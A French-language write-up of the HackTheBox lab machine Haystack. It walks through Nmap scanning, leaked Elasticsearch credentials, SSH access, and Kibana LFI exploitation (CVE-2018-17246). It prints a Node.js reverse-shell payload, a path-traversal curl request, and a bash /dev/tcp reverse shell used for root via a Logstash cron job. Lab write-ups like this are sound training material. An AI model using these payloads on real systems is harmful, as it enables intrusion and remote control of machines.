---
description: >-
  Haystack HackTheBox Easy Linux machine writeup covering LFI, CVE exploitation, and privilege escalation, with practical commands, foothold analysis, and privilege escalation notes.
icon: linux
layout:
  width: default
  title:
    visible: true
  description:
    visible: false
  tableOfContents:
    visible: true
  outline:
    visible: true
  pagination:
    visible: false
  metadata:
    visible: true
  tags:
    visible: true
  actions:
    visible: true
---
# Haystack HackTheBox Writeup
{% embed url="https://app.hackthebox.com/machines/195" %}

{% hint style="warning" %}
**Skills**:

* ElasticSearch Enumeration
* Information Leakage
* Kibana Enumeration
* Kibana Exploitation (CVE-2018-17246)
* Abusing Logstash (Privilege Escalation)
{% endhint %}

## Reconnaissance: <a href="#reconnaissance" id="reconnaissance"></a>

**Création de l'espace de travail :**

Nous établirons notre espace de travail en créant trois dossiers pour stocker les contenus importants, les exploits et les résultats de la reconnaissance à l'aide de Nmap.

<figure><img src="../../../.gitbook/assets/image (2336).png" alt="" width="563"><figcaption></figcaption></figure>

**Vérification de la Connectivité VPN**

Vérification de la connexion VPN pour assurer une communication stable avec la machine cible.

<figure><img src="../../../.gitbook/assets/image (2337).png" alt="" width="563"><figcaption></figcaption></figure>

**Recherche des ports ouverts avec Nmap :**

Exploration des ports ouverts et exportation dans le fichier "allPorts" dans le répertoire Nmap:

```bash
nmap -p- --open -sS --min-rate 5000 -vvv -Pn -n 10.10.10.115 -oG allPorts
```

<figure><img src="../../../.gitbook/assets/image (2338).png" alt=""><figcaption></figcaption></figure>

**Analyse des ports ouverts avec extractPorts:**

Utilisation de la fonction extractPorts pour afficher de manière synthétique les ports ouverts et les copier dans le clipboard (9200)

<figure><img src="../../../.gitbook/assets/image (2339).png" alt="" width="563"><figcaption></figcaption></figure>

Scan de la version des ports avec Nmap:

Utilisation de Nmap pour scanner la version des ports et extraction des informations dans le fichier "targeted" :

```bash
nmap -sCV -p22,80,9200 10.10.10.115 -oN targeted
```

<figure><img src="../../../.gitbook/assets/image (2340).png" alt=""><figcaption></figcaption></figure>

Pour résoudre les noms de domaine en adresses IP via DNS, on insère dans le fichier `/etc/hosts` le nom de domaine associé à son adresse IP:

<figure><img src="../../../.gitbook/assets/{49FF3A1D-8BE5-41CF-B2AE-BD2D00BE5923}.png" alt="" width="563"><figcaption></figcaption></figure>

## Analyse des Services Exposés

### Port 80 - Fuite d'Information

**Extraction des Métadonnées avec ExifTool**

<figure><img src="../../../.gitbook/assets/image (2341).png" alt="" width="563"><figcaption></figcaption></figure>

En analysant l'image trouvée sur le serveur avec `strings`, nous découvrons une chaîne encodée en base64 :

`bGEgYWd1amEgZW4gZWwgcGFqYXIgZXMgImNsYXZlIg==`

<figure><img src="../../../.gitbook/assets/image (2348).png" alt=""><figcaption></figcaption></figure>

Une fois décodée, cette chaîne révèle le message suivant : _"la aguja en el pajar es 'clave'"_.

<figure><img src="../../../.gitbook/assets/image (2349).png" alt="" width="563"><figcaption></figcaption></figure>

### ElasticSearch - Fuite d'Informations

#### Le port 9200 héberge ElasticSearch en version 6.4.2.

<figure><img src="../../../.gitbook/assets/image (2346).png" alt="" width="563"><figcaption></figcaption></figure>

{% hint style="info" %}
Elasticsearch est un moteur de recherche et d'analyse en temps réel, utilisé pour indexer et rechercher rapidement de grands volumes de données. Il s'intègre dans le stack ELK pour offrir des fonctionnalités avancées de visualisation et d'analyse des données.
{% endhint %}

<figure><img src="../../../.gitbook/assets/image (2342).png" alt=""><figcaption></figcaption></figure>

En accédant à l'URL `/_cat/indices?`, nous obtenons une liste d'indices avec leurs UUID. Pour extraire le contenu d'un indice, nous utilisons l'URL suivante :

`http://haystack.htb:9200/<index>/_search?pretty=true&size=1000`

<figure><img src="../../../.gitbook/assets/image (2350).png" alt=""><figcaption></figcaption></figure>

**Filtrage des Données avec Curl**

En utilisant l'indice `quotes` et en filtrant sur le mot clé _clave_, nous trouvons des informations pertinentes :

```bash
curl -s -X GET "http://haystack.htb:9200/quotes/_search?pretty=true&size=1000" | jq | grep -Ei "clave"
```

<figure><img src="../../../.gitbook/assets/image (2351).png" alt=""><figcaption></figcaption></figure>

**Décodage des Chaînes Encodées en base64**

Nous obtenons deux chaînes encodées en base64 qui, une fois décodées, révèlent les informations d'identification :

```bash
echo -n "cGFzczogc3BhbmlzaC5pcy5rZXk=" | base64 -d; echo
echo -n "dXNlcjogc2VjdXJpdHkg" | base64 -d; echo
```

<figure><img src="../../../.gitbook/assets/image (2347).png" alt=""><figcaption></figcaption></figure>

**Utilisateur :** `security`\
**Mot de Passe :** `spanish.is.key`

### Connexion SSH

Avec les identifiants récupérés, nous nous connectons à la machine cible via SSH et accédons à l'utilisateur :

```bash
ssh security@10.10.10.115
```

<figure><img src="../../../.gitbook/assets/image (2352).png" alt=""><figcaption></figcaption></figure>

### Flag user.txt :)

<figure><img src="../../../.gitbook/assets/image (2353).png" alt="" width="520"><figcaption></figcaption></figure>

**Une fois que vous avez accès au serveur Linux, voici les commandes à effectuer pour le traitement en terminal :**

```bash
script /dev/null -c bash
#contrôle Z

stty raw -echo; fg
reset xterm
export TERM=xterm
export SHELL=bash
stty rows 44 columns 184
```

**Cela permettra de travailler de manière beaucoup plus efficace et surtout plus confortable.**

## Privilege Escalation :

### Kibana (Redirection de port)

**Étape 1 : Identification des ports ouverts**

Tout d'abord, nous observons les ports ouverts en interne en utilisant la commande suivante :

```bash
netstat -nltp
```

Nous remarquons que le port **5601** attire notre attention.

<figure><img src="../../../.gitbook/assets/image (1195).png" alt=""><figcaption></figcaption></figure>

En effectuant une requête `curl` sur ce port, nous obtenons une page HTML de Kibana :

{% hint style="info" %}
**Kibana** est un logiciel de tableau de bord de visualisation de données disponible immédiatement pour Elasticsearch
{% endhint %}

<figure><img src="../../../.gitbook/assets/{05AA9A2D-D25F-4DC0-9821-C58BB7E41347}.png" alt=""><figcaption></figcaption></figure>

**Étape 2 : Redirection de port pour l'accès à Kibana**

Nous allons rediriger le port interne **5601** du serveur vers notre machine locale pour y accéder via notre navigateur. Cette redirection peut être réalisée via SSH avec la commande suivante :

```bash
ssh -L 5601:127.0.0.1:5601 security@10.10.10.115 -N
```

Cela redirige le port local 5601 de la machine cible vers le port 5601 de notre propre machine, permettant un accès direct

<figure><img src="../../../.gitbook/assets/image (1196).png" alt=""><figcaption></figcaption></figure>

**Étape 3 : Vérification de la version de Kibana**

En accédant à `http://localhost:5601/api/status`, nous observons le numéro de version de Kibana : **6.4.2**. Cette version est vulnérable à une attaque **Local File Inclusion (LFI)**, identifiée sous **CVE-2018-17246**.

<figure><img src="../../../.gitbook/assets/image (1197).png" alt=""><figcaption></figcaption></figure>

### Kibana Exploitation (CVE-2018-17246)

{% embed url="https://github.com/mpgn/CVE-2018-17246" %}

**Étape 4 : Exploitation de la vulnérabilité**

Pour exploiter cette vulnérabilité, nous allons créer un fichier JavaScript pour obtenir un shell inversé. Dans le répertoire `/tmp` de la machine cible, créez un fichier nommé `rev.js` avec le code suivant :

<pre class="language-javascript"><code class="lang-javascript"><strong>function(){
</strong>    var net = require("net"),
        cp = require("child_process"),
        sh = cp.spawn("/bin/sh", []);
    var client = new net.Socket();
    client.connect(443, "10.10.14.24", function(){
        client.pipe(sh.stdin);
        sh.stdout.pipe(client);
        sh.stderr.pipe(client);
    });
    return /a/; // Prevents the Node.js application form crashing
})();
</code></pre>

Ce script établira une connexion avec votre machine sur le port **443** pour ouvrir un shell.

**Étape 5 : Redirection de flux vers le fichier**

Ensuite, redirigez le flux vers le fichier `/dev/shm/rev.js` avec la commande suivante :

```bash
curl -s -X GET "http://localhost:5601/api/console/api_server?sense_version=@@SENSE_VERSION&apis=../../../../../../.../../../../dev/shm/rev.js"
```

**Étape 6 : Écoute sur le port pour le shell inversé**

Sur votre machine, démarrez un écouteur sur le port **443** pour capter le shell inversé :

```bash
nc -nlvp 443
```

Une fois connecté, vous aurez un shell sur la machine cible, permettant une élévation de privilèges.

<figure><img src="../../../.gitbook/assets/image (1198).png" alt=""><figcaption></figcaption></figure>

## Abusing Logstash

On recherche tous les fichiers accessibles avec l'utilisateur `kibana` :

```bash
find / -user kibana 2>/dev/null | grep -vE "usr|var|proc"
```

<figure><img src="../../../.gitbook/assets/image (1190).png" alt="" width="563"><figcaption></figcaption></figure>

En accédant à Logstash, on découvre trois fichiers de configuration :

* `filter.conf`
* `input.conf`
* `output.conf`

<figure><img src="../../../.gitbook/assets/image (1191).png" alt=""><figcaption></figcaption></figure>

{% hint style="warning" %}
En résumé, Logstash exécute une tâche cron qui vérifie toutes les 10 secondes si un fichier nommé `logstash_*` existe dans le répertoire `/opt/kibana/`. Si un fichier correspondant est trouvé et contient une commande avec un input spécifique, sous la forme :
{% endhint %}

`"message" => "Ejecutar\scomando\s:\s+%{GREEDYDATA:comando}"`

<figure><img src="../../../.gitbook/assets/image (1192).png" alt=""><figcaption></figcaption></figure>

Pour exploiter cette vulnérabilité, on crée un fichier nommé `logstash_exec` dans le répertoire `/opt/kibana/` avec le contenu suivant :

```bash
bash -i >& /dev/tcp/10.10.14.7/4444 0>&1
```

Ensuite, on écoute sur le port 4444, et on obtient un accès root.

<figure><img src="../../../.gitbook/assets/image (1193).png" alt=""><figcaption></figcaption></figure>

### Flag root :)

<figure><img src="../../../.gitbook/assets/image (1194).png" alt="" width="563"><figcaption></figcaption></figure>

<figure><img src="../../../.gitbook/assets/{9B8FBFCC-DFEE-4913-A59A-DEF636B4E84F}.png" alt="" width="522"><figcaption></figcaption></figure>
